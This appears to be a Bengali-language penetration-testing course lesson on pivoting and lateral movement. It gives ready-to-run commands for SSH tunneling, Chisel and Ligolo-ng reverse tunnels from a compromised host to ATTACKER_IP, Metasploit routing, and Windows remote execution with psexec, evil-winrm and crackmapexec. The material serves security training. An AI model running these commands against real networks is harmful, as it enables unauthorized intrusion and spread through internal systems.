# ক্লাস ৩৪: Pivoting ও Lateral Movement 🔄

## 📌 এই ক্লাসে যা শিখবেন

- Pivoting কী ও কেন প্রয়োজন
- SSH Tunneling
- Chisel, Ligolo, SOCKS Proxy
- Lateral Movement Techniques

---

## ১. Pivoting কী?

```
Attacker → [Internet] → Compromised Host → [Internal Network] → Target

Pivoting = একটি compromised হোস্টকে ব্যবহার করে
ইন্টারনাল নেটওয়ার্কের অন্য মেশিনে পৌঁছানো।

উদাহরণ:
├── Attacker: 10.10.14.5 (Kali)
├── Compromised: 10.10.10.50 (Web Server, dual-homed)
│   └── Internal NIC: 172.16.1.10
└── Target: 172.16.1.20 (Internal DB Server)
    → সরাসরি পৌঁছানো যায় না!
    → Compromised host দিয়ে pivot করতে হবে
```

---

## ২. SSH Tunneling

```bash
# Local Port Forwarding
# Attacker → Compromised (SSH) → Target
ssh -L 8080:172.16.1.20:80 user@10.10.10.50
# এখন localhost:8080 → 172.16.1.20:80

# Dynamic Port Forwarding (SOCKS Proxy)
ssh -D 9050 user@10.10.10.50
# proxychains nmap 172.16.1.0/24
# proxychains firefox → SOCKS5 localhost:9050

# Remote Port Forwarding
# Target থেকে Attacker এ port expose
ssh -R 8080:localhost:80 attacker@10.10.14.5
# Attacker: localhost:8080 → Target:80
```

---

## ৩. Chisel (HTTP Tunneling)

```bash
# Attacker (Server)
chisel server --reverse --port 8888

# Compromised Host (Client)
# SOCKS Proxy
chisel client ATTACKER_IP:8888 R:socks

# Port Forward
chisel client ATTACKER_IP:8888 R:8080:172.16.1.20:80

# Attacker → proxychains দিয়ে internal network access
proxychains nmap -sT 172.16.1.0/24
```

---

## ৪. Ligolo-ng (Modern Tunneling)

```bash
# Attacker
ligolo-proxy -selfcert -laddr 0.0.0.0:443

# Compromised Host
ligolo-agent -connect ATTACKER_IP:443 -ignore-cert

# Attacker (ligolo console):
session          # Session select
ifconfig         # Internal network দেখুন
start            # Tunnel start

# Route add (Linux)
sudo ip route add 172.16.1.0/24 dev ligolo
# এখন সরাসরি 172.16.1.0/24 access!
```

---

## ৫. Metasploit Pivoting

```bash
# Meterpreter session থেকে:
run autoroute -s 172.16.1.0/24

# SOCKS proxy
use auxiliary/server/socks_proxy
set SRVPORT 1080
run

# proxychains.conf:
# socks5 127.0.0.1 1080

# Port forward
portfwd add -l 3389 -p 3389 -r 172.16.1.20
# rdesktop localhost:3389
```

---

## ৬. Lateral Movement Windows

```bash
# WMI
wmiexec.py domain/admin:password@target

# PsExec
psexec.py domain/admin:password@target

# Evil-WinRM (WinRM port 5985/5986)
evil-winrm -i target -u admin -p password

# RDP
xfreerdp /u:admin /p:password /v:target

# CrackMapExec (Mass execution)
crackmapexec smb 172.16.1.0/24 -u admin -p password -x "whoami"
```

---

## ✅ চেকলিস্ট

- [ ] Pivoting কনসেপ্ট বুঝি
- [ ] SSH tunneling (local, dynamic, remote) পারি
- [ ] Chisel ব্যবহার করতে পারি
- [ ] proxychains ব্যবহার জানি
- [ ] Lateral Movement tools জানি

---

[⬅️ আগের ক্লাস](class-33.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩৫ — C2 Frameworks](class-35.md)
